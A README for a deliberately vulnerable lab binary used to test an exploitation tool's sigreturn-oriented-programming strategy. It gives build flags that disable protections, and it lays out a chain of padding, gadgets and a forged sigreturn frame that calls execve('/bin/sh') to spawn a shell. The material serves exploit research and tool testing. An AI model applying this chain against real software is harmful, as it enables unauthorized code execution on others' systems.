# SROP proof

A minimal sigreturn-oriented-programming target used to prove Talon's
`Srop` strategy (and `srop_tools::SigreturnFrameX64`) against a real Linux
kernel, not just a unit test.

## Build and run

```sh
gcc -no-pie -fno-stack-protector -o vuln vuln.c
setarch $(uname -m) -R ./vuln   # disable ASLR for stable addresses
```

The binary prints two gadget addresses, then reads into a 64-byte buffer:

```
pop_rax_ret @ 0x...
syscall_ret @ 0x...
```

## Exploit shape

```
padding (72 bytes to the saved return address)
pop_rax_ret            # rax = 15 (rt_sigreturn)
15
syscall_ret            # perform rt_sigreturn, kernel restores the frame
<sigreturn frame>      # rax = 59 (execve), rdi = "/bin/sh", rip = syscall_ret
```

The frame is laid out by `srop_tools::SigreturnFrameX64` and emitted by the
interpreter's `srop_execve(binsh_addr, syscall_gadget)` helper, so the script
only needs the two leaked addresses plus a `/bin/sh` address (e.g. from libc).

## Status

Proven on a real Linux kernel (`setarch -R`): `exploit.py` builds the same
31-word frame `SigreturnFrameX64` encodes (rdi at word 13, rax at 18, rsp at 20,
rip at 21, eflags at 22, csgsfs at 23) and the shell it spawns prints `id`
(`uid=...`). This confirms the frame layout, not the `srop_tools` to_bytes path;
a Talon-CLI-driven run is the remaining integration step.
